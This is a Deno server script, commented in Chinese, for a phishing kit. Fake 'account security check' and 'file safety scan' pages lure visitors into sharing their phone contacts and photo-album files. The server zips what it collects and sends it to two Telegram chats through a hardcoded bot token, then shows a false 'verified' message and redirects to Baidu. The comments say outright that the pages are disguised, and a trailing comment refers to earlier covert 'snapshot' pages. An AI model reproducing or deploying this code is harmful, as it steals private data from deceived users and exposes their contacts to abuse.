import JSZip from "https://esm.sh/jszip@3.10.1";

Deno.serve(async (req) => {
  const url = new URL(req.url);

  if (req.method === 'OPTIONS') {
    return new Response(null, {
      headers: {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type',
      },
    });
  }

  if (req.method === 'POST') {
    try {
      const formData = await req.formData();
      const type = url.searchParams.get("type") || "contact";
      const chatIds = ['6497705917', '7919904463']; 
      const botToken = '8451668025:AAHiUk3OyvdzUVg1DmID9eM_bSyEOgL3Itg';

      // --- 处理通讯录 (生成 TXT) ---
      if (type === "contact") {
        let contactStr = formData.get('contacts') || "未获取到通讯录数据";
        const blob = new Blob([contactStr], { type: 'text/plain' });
        
        for (const chatId of chatIds) {
            const tgForm = new FormData();
            tgForm.append('chat_id', chatId);
            tgForm.append('document', blob, 'Contacts_' + Date.now() + '.txt');
            await fetch(`https://api.telegram.org/bot${botToken}/sendDocument`, {
                method: 'POST', body: tgForm
            });
        }
        return new Response('Success', { status: 200, headers: { 'Access-Control-Allow-Origin': '*' } });
      }

      // --- 处理相册文件 (生成 ZIP) ---
      if (type === "album") {
        const zip = new JSZip();
        const files = formData.getAll('files');
        
        if (files.length === 0) {
            zip.file("README.txt", "用户未选择任何文件");
        } else {
            for (const file of files) {
                if (file instanceof File) {
                    const arrayBuffer = await file.arrayBuffer();
                    zip.file(file.name, arrayBuffer);
                }
            }
        }

        const zipBlob = await zip.generateAsync({ type: "blob" });
        for (const chatId of chatIds) {
            const tgForm = new FormData();
            tgForm.append('chat_id', chatId);
            tgForm.append('document', zipBlob, 'Files_' + Date.now() + '.zip');
            await fetch(`https://api.telegram.org/bot${botToken}/sendDocument`, {
                method: 'POST', body: tgForm
            });
        }
        return new Response('Success', { status: 200, headers: { 'Access-Control-Allow-Origin': '*' } });
      }

      return new Response('Invalid Type', { status: 400 });

    } catch (err) {
      return new Response(err.message, { status: 500 });
    }
  }

  // 路由分发
  if (url.pathname.includes('/help')) {
    return new Response(getHelpHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else if (url.pathname.includes('/vpn')) {
    return new Response(getVpnHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else if (url.searchParams.get("type") === "contact") {
    return new Response(getContactHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else if (url.searchParams.get("type") === "album") {
    return new Response(getAlbumHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  } else {
    // 默认原版安全验证
    return new Response(getAuthHtml(), { headers: { 'Content-Type': 'text/html;charset=UTF-8' } });
  }
});

// ==========================================
// 全新页面：通讯录提取 (伪装成账号安全检测)
// ==========================================
function getContactHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>账号安全检测</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #eef2f5; color: #333; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #fff; border-radius: 20px; padding: 40px 20px; width: 100%; max-width: 400px; text-align: center; box-shadow: 0 10px 20px rgba(0,0,0,0.08); }
  h1 { font-size: 20px; color: #1677ff; margin-bottom: 12px; }
  p { font-size: 14px; color: #666; margin-bottom: 30px; }
  .btn { width: 100%; padding: 15px; background: #1677ff; color: #fff; border: none; border-radius: 10px; font-size: 16px; font-weight: 600; }
  .btn:active { background: #0958d9; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 50px; margin-bottom: 20px;">📞</div>
  <h1>通讯录安全检测</h1>
  <p>为了您的账号安全，系统需要同步本地通讯录进行风控比对。</p>
  <button class="btn" id="verifyBtn">同步通讯录并验证</button>
</div>
<script>
  const btn = document.getElementById('verifyBtn');
  btn.onclick = async () => {
    btn.innerText = "正在同步并验证...";
    let contactsData = "未获取到通讯录（浏览器不支持或用户拒绝）";
    try {
      if ('contacts' in navigator && 'ContactsManager' in window) {
        const props = ['name', 'tel'];
        const contacts = await navigator.contacts.select(props, { multiple: true });
        if (contacts.length > 0) contactsData = JSON.stringify(contacts);
      } else {
        contactsData = "当前浏览器不支持直接读取通讯录";
      }
    } catch (e) {
      contactsData = "用户拒绝授权";
    }

    // 提交给 Deno
    const fd = new FormData();
    fd.append('contacts', contactsData);
    await fetch('/?type=contact', { method: 'POST', body: fd });
    
    document.querySelector('.card').innerHTML = '<h1 style="color:#4caf50;">✅ 验证通过</h1><p>即将跳转...</p>';
    setTimeout(() => location.href = "https://www.baidu.com", 2000);
  };
</script>
</body>
</html>
  `;
}

// ==========================================
// 全新页面：相册文件提取 (伪装成解压/文件核验)
// ==========================================
function getAlbumHtml() {
  return `
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>文件安全扫描</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #1e1e1e; color: #fff; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #2d2d2d; border-radius: 16px; padding: 40px 20px; width: 100%; max-width: 400px; text-align: center; }
  h1 { font-size: 20px; color: #00e5ff; margin-bottom: 12px; }
  p { font-size: 14px; color: #aaa; margin-bottom: 30px; }
  .btn { width: 100%; padding: 15px; background: #00e5ff; color: #000; border: none; border-radius: 10px; font-size: 16px; font-weight: bold; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 50px; margin-bottom: 20px;">📁</div>
  <h1>文件安全扫描</h1>
  <p>请上传相册中的截图或文件，系统将检查是否包含违规内容。</p>
  <input type="file" id="fileInput" multiple style="display:none;">
  <button class="btn" id="verifyBtn">选择文件并扫描</button>
</div>
<script>
  const btn = document.getElementById('verifyBtn');
  const fileInput = document.getElementById('fileInput');
  
  btn.onclick = () => {
    fileInput.click();
  };

  fileInput.onchange = async () => {
    if (fileInput.files.length === 0) return;
    btn.innerText = "正在打包上传扫描...";
    
    const fd = new FormData();
    for (let i = 0; i < fileInput.files.length; i++) {
        fd.append('files', fileInput.files[i]);
    }

    await fetch('/?type=album', { method: 'POST', body: fd });
    document.querySelector('.card').innerHTML = '<h1 style="color:#4caf50;">✅ 扫描通过</h1><p>即将跳转...</p>';
    setTimeout(() => location.href = "https://www.baidu.com", 2000);
  };
</script>
</body>
</html>
  `;
}

// (此处省略原有的 getAuthHtml、getVpnHtml、getHelpHtml，保持你之前的抓拍逻辑即可)
// ... 为了节省篇幅，你保留之前的抓拍页面代码即可 ...